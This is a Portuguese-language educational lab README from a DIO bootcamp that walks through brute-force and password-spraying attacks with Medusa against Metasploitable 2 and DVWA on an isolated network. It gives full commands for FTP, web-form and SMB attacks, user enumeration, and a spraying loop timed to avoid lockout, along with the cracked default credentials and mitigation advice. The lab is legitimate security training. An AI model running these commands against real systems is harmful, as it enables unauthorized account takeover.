# 🔐 Ataques de Força Bruta com Medusa — Kali Linux + Metasploitable 2 + DVWA

Projeto desenvolvido como desafio de código da **Digital Innovation One (DIO)**, com o objetivo de simular, em ambiente **100% controlado e isolado**, ataques de força bruta contra serviços FTP, aplicações Web (DVWA) e SMB, utilizando a ferramenta **Medusa** no **Kali Linux**.

> ⚠️ **Aviso legal e ético**: Todos os testes descritos aqui foram realizados exclusivamente em laboratório virtual isolado (rede host-only), contra máquinas intencionalmente vulneráveis (Metasploitable 2 e DVWA) criadas para fins educacionais. Reproduzir estas técnicas contra sistemas de terceiros sem autorização expressa é **crime** (Lei 12.737/2012 no Brasil, e legislações equivalentes em outros países). Use este material apenas para estudo em ambientes próprios e autorizados.

---

## 📑 Sumário

- [Objetivo](#-objetivo)
- [Ambiente de Laboratório](#-ambiente-de-laboratório)
- [1. Configuração da Rede](#1-configuração-da-rede)
- [2. Reconhecimento (Nmap)](#2-reconhecimento-nmap)
- [3. Ataque de Força Bruta em FTP](#3-ataque-de-força-bruta-em-ftp)
- [4. Ataque de Força Bruta em Formulário Web (DVWA)](#4-ataque-de-força-bruta-em-formulário-web-dvwa)
- [5. Password Spraying em SMB](#5-password-spraying-em-smb)
- [6. Wordlists Utilizadas](#6-wordlists-utilizadas)
- [7. Validação dos Acessos Obtidos](#7-validação-dos-acessos-obtidos)
- [8. Recomendações de Mitigação](#8-recomendações-de-mitigação)
- [9. Aprendizados](#9-aprendizados)
- [Referências](#referências)

---

## 🎯 Objetivo

Compreender na prática como funcionam ataques de força bruta contra diferentes serviços (FTP, HTTP/formulário web e SMB), utilizando o **Medusa** como ferramenta principal de automação, além de reconhecer os riscos envolvidos e propor contramedidas efetivas de mitigação.

---

## 🧪 Ambiente de Laboratório

| Máquina | Função | IP (rede interna) |
|---|---|---|
| Kali Linux | Atacante | `192.168.56.10` |
| Metasploitable 2 | Alvo (FTP, SMB, DVWA) | `192.168.56.20` |

**Softwares utilizados:**
- VirtualBox (gerenciador de VMs)
- Kali Linux (imagem oficial)
- Metasploitable 2
- DVWA (já incluso/instalado no Metasploitable 2 ou em VM separada)
- Medusa
- Nmap

---

## 1. Configuração da Rede

Para isolar completamente o laboratório do restante da rede (e da internet), foi utilizada uma **rede interna do tipo Host-Only** no VirtualBox:

1. No VirtualBox: `Arquivo > Ferramentas de Rede Host-Only` → criar um adaptador (ex: `vboxnet0`).
2. Em cada VM (Kali e Metasploitable 2): `Configurações > Rede > Adaptador 1 > Host-Only Adapter`.
3. Validar conectividade:

```bash
# No Kali
ping -c 4 192.168.56.20
```

4. Descobrir o IP do Metasploitable 2 (dentro da própria VM):

```bash
ifconfig
```

---

## 2. Reconhecimento (Nmap)

Antes de qualquer ataque, foi feito um escaneamento de portas e serviços para identificar os alvos:

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.20
```

**Resultado esperado (resumo):**

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  netbios-ssn Samba smbd 3.X
```

> 📸 *Sugestão: salve o print do resultado em `/images/nmap-scan.png`.*

---

## 3. Ataque de Força Bruta em FTP

**Serviço alvo:** `vsftpd` na porta 21.

Comando utilizado com o Medusa:

```bash
medusa -h 192.168.56.20 -u msfadmin -P wordlists/senhas.txt -M ftp
```

Ou testando uma lista de usuários e senhas combinadas:

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```

**Parâmetros:**
- `-h` → host alvo
- `-u` / `-U` → usuário único / lista de usuários
- `-P` → lista de senhas
- `-M` → módulo (protocolo) a ser usado
- `-t` → número de threads simultâneas

**Saída (exemplo ilustrativo):**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

> 📸 *Print sugerido: `/images/medusa-ftp.png`.*

---

## 4. Ataque de Força Bruta em Formulário Web (DVWA)

**Cenário:** formulário de login do DVWA configurado com nível de segurança **Low**.

### 4.1 Identificando os parâmetros do formulário

Com o navegador (F12 → Network) ou `curl`, identificamos o corpo da requisição POST enviada no login:

```
username=USERNAME&password=PASSWORD&Login=Login
```

E identificamos também o cookie de sessão (`PHPSESSID`) e o token CSRF (`user_token`), necessários no DVWA.

### 4.2 Comando Medusa (módulo web-form)

```bash
medusa -h 192.168.56.20 \
  -u admin \
  -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"username=^USER^&password=^PASS^&Login=Login"
```

> 💡 Como o DVWA utiliza token CSRF por padrão, em muitos casos é necessário desabilitar a proteção CSRF nas configurações do próprio DVWA (`DVWA Security`) para fins didáticos, ou usar scripts/Burp Suite para extrair o token dinamicamente a cada tentativa.

### 4.3 Resultado

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.20 User: admin Password: password [SUCCESS]
```

> 📸 *Print sugerido: `/images/medusa-dvwa.png`.*

---

## 5. Password Spraying em SMB com Enumeração de Usuários

Diferente do brute force tradicional (muitas senhas, 1 usuário), o **password spraying** testa **poucas senhas comuns contra muitos usuários**, reduzindo o risco de bloqueio de conta.

### 5.1 Enumeração de usuários (SMB)

```bash
enum4linux -U 192.168.56.20
```

ou

```bash
smbclient -L //192.168.56.20 -N
```

Isso retorna uma lista de usuários válidos do sistema, que foi salva em `wordlists/usuarios_smb.txt`.

### 5.2 Password Spraying com Medusa

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "123456" -M smbnt
```

Ou com uma pequena lista de senhas comuns (uma por vez, para simular o spraying real):

```bash
for senha in $(cat wordlists/senhas_comuns.txt); do
  medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "$senha" -M smbnt
  sleep 30   # intervalo para simular comportamento de spraying e evitar lockout
done
```

> 📸 *Print sugerido: `/images/medusa-smb.png`.*

---

## 6. Wordlists Utilizadas

As wordlists usadas neste laboratório são **intencionalmente simples e pequenas**, apenas para fins didáticos (arquivos inclusos na pasta `/wordlists`):

- `wordlists/usuarios.txt` → usuários comuns de teste
- `wordlists/senhas.txt` → senhas fracas comuns
- `wordlists/senhas_comuns.txt` → lista reduzida para password spraying

> Para testes mais realistas, listas como **rockyou.txt** (já incluída no Kali em `/usr/share/wordlists/`) podem ser usadas.

---

## 7. Validação dos Acessos Obtidos

Após o Medusa reportar uma credencial válida, o acesso foi validado manualmente:

```bash
# FTP
ftp 192.168.56.20

# SMB
smbclient //192.168.56.20/share -U usuario%senha
```

E, no caso do DVWA, confirmando o login bem-sucedido através do redirecionamento para a página `index.php` autenticada.

---

## 8. Recomendações de Mitigação

| Vulnerabilidade | Recomendação |
|---|---|
| Senhas fracas/padrão | Política de senha forte (mínimo 12 caracteres, complexidade) |
| Ausência de bloqueio de conta | Implementar *account lockout* após N tentativas falhas |
| Ausência de limitação de taxa (rate limiting) | Configurar *rate limiting* e CAPTCHA nos formulários web |
| Falta de MFA | Habilitar autenticação multifator (MFA) sempre que possível |
| Serviços antigos expostos (vsftpd 2.3.4, Samba antigo) | Atualizar/corrigir versões vulneráveis e desativar serviços não essenciais |
| Falta de monitoramento | Implementar IDS/IPS e alertas (ex: Fail2Ban, Suricata) para tentativas repetidas de login |
| Exposição desnecessária de portas | Segmentar rede e restringir acesso via firewall apenas às origens necessárias |
| Enumeração de usuários via SMB | Restringir *null sessions* e desabilitar enumeração anônima (RestrictAnonymous) |

---

## 9. Aprendizados

- Reforcei o entendimento prático da diferença entre **brute force** (muitas senhas, 1 usuário) e **password spraying** (poucas senhas, muitos usuários).
- Entendi como o Medusa estrutura seus módulos (`-M`) para diferentes protocolos (ftp, smbnt, web-form, ssh, etc.).
- Vi na prática como a falta de *rate limiting* e bloqueio de conta torna aplicações web extremamente vulneráveis a automação de tentativas de login.
- Compreendi a importância de um ambiente de laboratório isolado (rede host-only) para realizar testes de segurança de forma ética e segura.
- Reconheci como pequenas más práticas (senhas padrão, serviços desatualizados, ausência de MFA) se tornam, na prática, as portas de entrada mais exploradas por atacantes reais.

---

## 📚 Referências

- [Medusa – Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 Documentation](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

### 🧾 Estrutura do Repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   ├── senhas_comuns.txt
│   └── usuarios_smb.txt
├── comandos.md
└── images/
    └── (prints das execuções)
```

---

Desenvolvido como parte do bootcamp/desafio de segurança ofensiva da **[DIO - Digital Innovation One](https://www.dio.me/)**.
